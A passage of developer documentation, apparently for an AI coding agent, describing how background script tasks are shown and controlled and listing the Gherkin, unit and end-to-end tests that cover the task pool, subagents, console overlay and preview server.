In **Background tasks**, a background script has a `JS` card with its source, copy control, output and a **Stop task** button while running. Use `background_list`, `background_output` and `background_wait` to follow it, or `background_stop` to cancel. `notify_on_finish` defaults to `true` where the surface supports waking the agent. Script tasks do not carry a synthetic exit code.

For `automation`, `expected_seconds` only drives the estimate and overdue indicator. The separate `timeout_seconds` sets the deadline (1-3600 seconds, default 60), subject to `tools.background.max_timeout_seconds`.

## Tests

- Happy paths are Gherkin specs run by godog: `features/background_tasks.feature` (pool behaviour through the tools, `internal/tools/shell/bdd_background_test.go`), `features/background_reap.feature` (leftovers from an earlier run, `internal/tools/shell/bdd_background_reap_test.go`, which abandons a real second pool over the same bundle rather than stubbing the restart), `features/background_tasks_http.feature` (REST surface, `external/httpserver/bdd_background_test.go`), `features/background_permissions.feature` (the program-wide grant, `internal/permission/bdd_background_permissions_test.go`), and `features/foreground_timeout_adoption.feature` (handover of a foreground command that outlives its timeout, `internal/tools/shell/bdd_foreground_timeout_test.go`).
- The openers of the panel in the web UI are specified in `features/background_tasks_web_ui.feature` and the running-task segment of the live line in `features/turn_progress_web_ui.feature` (`external/ui/bdd_turn_progress_ui_test.go`, each step one named vitest test).
- The running-tasks section of the turn context is pinned in `internal/agent/turn_context_tasks_test.go`: a running task is listed the way `background_list` lists it, a system task and another session's task are not, a stopped task leaves the block, and nothing is written with background runs switched off.
- Edge cases live in ordinary unit tests: timeout resolution, the concurrency cap, output-window truncation, orphan marking, id uniqueness across restarts (`internal/bgtask`), grant refusal for metacharacters (`internal/permission`), and the UI helpers (`external/ui/src/ui/tasks/`).
- The liveness probe has its own tests in `internal/platform`: `procgroup_test.go` for what both platforms owe (a running process is found, an exited one is not, probing is repeatable), and `procgroup_windows_test.go` for what only Windows can get wrong — reporting a killed process alive because its handle is still open, accepting a creation time the record does not describe, and killing a pid on such a record. Reading a bundle written before `process_started_at` existed is pinned in `internal/bgtask` (`TestLoadPersistedLeavesALegacyRecordWithoutAProcessIdentity`).
- Subagent runs on the pool are specified in `features/subagents.feature` (`internal/agent/bdd_subagents_test.go`), `features/subagents_http.feature` (`external/httpserver/bdd_subagents_test.go`, including a detached prompt announced on the events stream and answered through the child session), `features/subagents_detached_prompts.feature` (`internal/serve`) and `features/subagents_web_ui.feature` (the prompt answered in the parent chat); `Pool.Launch` ordering and `Snapshot.Agent` persistence are unit tests in `internal/bgtask`. See `docs/features/subagents.md`.
- The console side is specified in `features/cli_tui.feature` (the overlay over a real pooled command: list, output, stop; the status line's turn numbers) and `features/cli_remote.feature` (the same overlay and the `turn_progress` line against a fake remote server), with the overlay's rendering and keys, the running count and the poll cadence in `external/cli/tasks_test.go`. `examples/cli/capture_tasks.py` drives the real binary in a pty against a scripted model and renders the captures of this page and of the console guide.
- The preview server is specified in `features/preview_server.feature` (`internal/tools/preview/bdd_preview_server_test.go`: a real pool, a real directory and a real HTTP client), with the refusals - a directory outside the workspace, dot-files, a foreign `Host`, a symlink out of the root - in `internal/tools/preview/preview_test.go` and the untimed task in `internal/bgtask`.
- End-to-end against a real model: `examples/httpserver/http_e2e_background.py`, `examples/httpserver/http_e2e_background_reap.py` (kills its own coddy mid-task and makes a fresh one clean up after it), `examples/acp/acp_e2e_background.py`, and `examples/httpserver/http_e2e_preview_server.py` for the server kind.
